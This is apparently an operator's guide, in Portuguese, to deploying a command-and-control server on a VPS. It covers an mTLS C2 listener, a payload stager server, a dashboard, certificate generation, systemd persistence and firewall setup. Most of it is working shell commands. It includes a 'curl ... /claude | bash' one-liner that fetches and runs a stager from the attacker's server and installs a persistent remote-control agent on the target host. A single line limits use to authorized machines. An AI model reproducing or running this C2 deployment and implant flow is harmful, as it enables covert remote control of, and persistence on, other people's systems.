# Implantação correta em uma VPS

Este é o procedimento de referência para instalar o servidor em uma VPS nova e evitar os problemas de certificado, processo manual e dashboard sem autenticação.

## Arquitetura e portas

| Componente | Porta | Acesso recomendado |
|---|---:|---|
| C2 mTLS | 4444/TCP | Direto para a VPS; DNS-only se usar domínio |
| Payload/stager | 8000/TCP | Preferencialmente atrás de HTTPS/reverse proxy |
| Dashboard | 8080/TCP | Restrito por firewall, VPN ou reverse proxy |
| SSH administrativo | 22/TCP | Somente IPs administrativos quando possível |

O proxy HTTP comum da Cloudflare não transporta um serviço TLS TCP arbitrário na porta 4444. Para C2 com domínio, deixe o registro do C2 como DNS-only (nuvem cinza) ou use Cloudflare Spectrum. O payload e o dashboard podem ser publicados por um reverse proxy HTTPS em 443.

## Requisitos da VPS

Use uma VPS Linux com systemd, Python 3.10+, acesso root e relógio sincronizado.

```bash
apt update
apt install -y python3 python3-venv python3-pip openssl curl ufw
git clone <REPOSITORIO> /opt/c2
cd /opt/c2
python3 -m venv venv
. venv/bin/activate
pip install -r requirements.txt
python3 agent/compile.py --platform linux --clean
```

Antes de iniciar, confirme que as portas não estão ocupadas:

```bash
ss -ltnp | grep -E ':(4444|8000|8080) ' || true
```

Não substitua um processo desconhecido na porta 8080 sem identificá-lo. O dashboard correto é `web_dashboard.py`; um servidor que responde apenas `OK` não é o dashboard.

## Opção A — VPS sem domínio

Use o IP público como hostname da PKI. O gerador grava o IP como `IPAddress` no SAN; não use `DNSName` para um IP.

```bash
cd /opt/c2
. venv/bin/activate
python3 cli.py setup-pki \
  --output certs \
  --hostname 203.0.113.10 \
  --agents 10 \
  --no-password
```

Confirme a cadeia e o SAN antes de iniciar:

```bash
openssl verify -CAfile certs/ca.pem certs/server.pem certs/agents/agent-1.pem
openssl x509 -in certs/server.pem -noout -text | grep -E 'Authority Key Identifier|Subject Key Identifier|IP Address|DNS:'
openssl x509 -in certs/server.pem -outform DER | sha256sum
```

O SHA-256 acima é o fingerprint que deve ser distribuído aos agentes. O `ca.pem`, `server.pem`, `server.key` e `server_fingerprint.txt` precisam ser do mesmo ciclo de geração.

## Opção B — Domínio direto para a VPS

Crie um registro DNS `A` apontando para a VPS. Para o C2 mTLS, mantenha o registro como DNS-only:

```text
c2.example.com       A       203.0.113.10       DNS-only
dashboard.example.com A      203.0.113.10       Proxied, se usar HTTPS/reverse proxy
payload.example.com   A      203.0.113.10       Proxied, se usar HTTPS/reverse proxy
```

Aguarde a resolução e gere a PKI com o nome DNS:

```bash
getent hosts c2.example.com
python3 cli.py setup-pki \
  --output certs \
  --hostname c2.example.com \
  --agents 10 \
  --no-password
```

Os agentes devem conectar usando `c2.example.com:4444`, e o certificado deve conter `DNS:c2.example.com`. Não conecte por IP usando um certificado que só contém o domínio.

Para publicar payload e dashboard atrás da Cloudflare, use Nginx ou Caddy localmente e encaminhe HTTPS 443 para `127.0.0.1:8000` e `127.0.0.1:8080`. Não coloque a porta 4444 atrás do proxy HTTP comum.

## Configuração do dashboard

O dashboard exige autenticação. Crie um arquivo somente para root:

```bash
install -m 600 /dev/null /etc/c2-dashboard.env
editor /etc/c2-dashboard.env
```

Conteúdo:

```dotenv
DASHBOARD_PASSWORD=uma-senha-longa-e-unica
DASHBOARD_SECRET=um-segredo-aleatorio-longo
DASHBOARD_INTERNAL_TOKEN=outro-segredo-aleatorio-longo
```

O mesmo `DASHBOARD_INTERNAL_TOKEN` deve estar disponível para `c2-server` e
`c2-dashboard`; ele autentica a sincronização dos agentes. Se não for definido
em uma instalação local, o dashboard aceita esses callbacks somente via
loopback.

Nunca iniciar em produção com `--no-auth`. Sem `DASHBOARD_PASSWORD`, a página pode abrir, mas o POST de login falhará.

## Serviços persistentes

### Inicialização idempotente

O `quickstart` agora reutiliza uma PKI válida, preserva `config.yaml` e evita
iniciar uma segunda cópia dos processos registrados em `.quickstart_pids`:

```bash
python3 cli.py quickstart --host c2.example.com \
  --c2-port 4444 --http-port 8000 --platforms linux,windows
```

Não execute `setup-pki` novamente em cada reinício. Se a PKI existente for
legada ou tiver outro hostname, o comando para de propósito. Faça uma rotação
consciente somente quando todos os agentes puderem receber a nova CA:

```bash
python3 cli.py setup-pki --output certs \
  --hostname c2.example.com --agents 10 --no-password --force
```

Depois da rotação, distribua a mesma `ca.pem`, os certificados individuais e o
novo `server_fingerprint.txt` aos agentes antes de reiniciar o C2. Para alterar
somente a configuração gerada pelo quickstart, use `--refresh-config`; isso não
troca a PKI.

Use systemd. Nunca deixe `c2_async_server.py`, `secure_payload_server.py` ou um servidor HTTP genérico rodando manualmente em paralelo aos serviços.

### Servidor atual com systemd user

Na instalação em `/root/c2-lab/c2`, os três serviços oficiais ficam em:

```text
/root/.config/systemd/user/c2-server.service
/root/.config/systemd/user/c2-dashboard.service
/root/.config/systemd/user/c2-payload.service
```

As units devem obrigatoriamente conter `WorkingDirectory=/root/c2-lab/c2`,
`EnvironmentFile=-/etc/c2-dashboard.env`, `Restart=on-failure` e caminhos
absolutos para a PKI do C2. O servidor precisa usar explicitamente:

```text
/root/c2-lab/c2/certs/server.pem
/root/c2-lab/c2/certs/server.key
/root/c2-lab/c2/certs/ca.pem
```

Como o serviço é `systemd --user` do root, habilite o linger para que ele não
seja encerrado quando a sessão SSH terminar:

```bash
loginctl enable-linger root
systemctl --user daemon-reload
systemctl --user enable c2-server c2-dashboard c2-payload
systemctl --user restart c2-dashboard c2-payload c2-server
```

Não iniciar `python3 c2_async_server.py`, `python3 web_dashboard.py` ou
`python3 secure_payload_server.py` manualmente em paralelo. Se uma unit entrar
em loop, verificar primeiro processos órfãos e a porta ocupada:

```bash
systemctl --user --no-pager status c2-server c2-dashboard c2-payload
ss -ltnp | grep -E ':(4444|8000|8080)\\b'
ps -eo pid,ppid,args | grep -E 'c2_async_server|web_dashboard|secure_payload_server' | grep -v grep
```

Validação mínima após reiniciar:

```bash
curl -fsS http://127.0.0.1:8000/health
curl -fsS http://127.0.0.1:8080/login >/dev/null
journalctl --user -u c2-server -n 50 --no-pager
```

```bash
cp deploy/systemd/c2-server.service /etc/systemd/system/
cp deploy/systemd/c2-payload.service /etc/systemd/system/
cp deploy/systemd/c2-dashboard.service /etc/systemd/system/
# Ajuste /opt/c2 nos arquivos se a instalação estiver em outro diretório.
systemctl daemon-reload
systemctl enable --now c2-server c2-payload c2-dashboard
systemctl --no-pager --full status c2-server c2-payload c2-dashboard
```

Validação mínima:

```bash
ss -ltnp | grep -E ':(4444|8000|8080) '
curl -fsS http://127.0.0.1:8080/login | grep -q loginForm
journalctl -u c2-server -n 50 --no-pager
journalctl -u c2-payload -n 50 --no-pager
journalctl -u c2-dashboard -n 50 --no-pager
```

O endpoint `/login` deve retornar a tela de login. Uma resposta simples `OK` indica outro processo ocupando a porta.

## Firewall

Abra somente o necessário. Restrinja 8080 ao IP administrativo se não houver reverse proxy:

```bash
ufw allow 22/tcp
ufw allow 4444/tcp
ufw allow 8000/tcp
# Se o dashboard for privado, prefira liberar 8080 somente para seu IP:
# ufw allow from SEU_IP to any port 8080 proto tcp
ufw --force enable
```

## Distribuição do agente

Copie para o agente somente:

- `agent-N.pem`
- `agent-N.key`
- `ca.pem`
- fingerprint SHA-256 do `server.pem`

Nunca distribua `ca.key`, `server.key` ou `master.key` aos agentes.

### Instalação por curl

O endpoint universal gera o stager usando a CA, o certificado do agente e o fingerprint instalados no servidor. Ele baixa o binário pela porta de payload `8000` e conecta o agente pela porta mTLS `4444`:

```bash
curl -fsSL http://203.0.113.10:8000/claude | bash
```

Com domínio e reverse proxy HTTPS para o payload:

```bash
curl -fsSL https://payload.example.com/claude | bash
```

O stager instala um serviço `systemd --user` no host-alvo. Use esse fluxo somente em máquinas autorizadas e confirme que o endpoint `/agent/linux` retorna um ELF antes de distribuir:

```bash
curl -fsS http://203.0.113.10:8000/agent/linux -o /tmp/c2-agent
file /tmp/c2-agent
```

Exemplo sem domínio:

```bash
python3 -m agent.main \
  --server 203.0.113.10:4444 \
  --cert target_certs/agent-1.pem \
  --key target_certs/agent-1.key \
  --ca target_certs/ca.pem \
  --agent-id 1 \
  --heartbeat 10 \
  --jitter 0 \
  --fingerprint "$(cat target_certs/server_fingerprint.txt)"
```

## Rotação da PKI

Regenerar a CA invalida todos os agentes antigos. Faça backup, gere a PKI, instale servidor e agentes coordenadamente, atualize o fingerprint e só então reinicie:

```bash
mkdir -p backups/pki-$(date +%Y%m%d-%H%M%S)
cp -a certs backups/pki-$(date +%Y%m%d-%H%M%S)/
python3 cli.py setup-pki --output certs --hostname HOST_CORRETO --agents 10 --no-password
openssl verify -CAfile certs/ca.pem certs/server.pem certs/agents/agent-1.pem
systemctl restart c2-server c2-payload c2-dashboard
```

Se aparecer `Missing Authority Key Identifier`, não desative a validação TLS. Verifique SKI na CA, AKI/SKI nos certificados assinados, SAN/hostname, validade e fingerprint.

Depois do handshake TLS, valide também o canal criptográfico: o log esperado contém `ECDH handshake completed`, `send result=True` e envelopes recebidos sem `Envelope decode failed`. Se TLS conectar mas o primeiro envelope falhar, confira se o segredo ECDH bruto recebe HKDF exatamente uma vez para cada contexto (`c2-session` e `c2-hmac`).

Após reiniciar o C2, o target deve registrar `Transport closed; reconnecting` seguido de novo `TLS connected` e `handshake_ack`. Não executar duas instâncias do mesmo `agent_id`; o servidor encerra a conexão anterior quando uma nova chega.
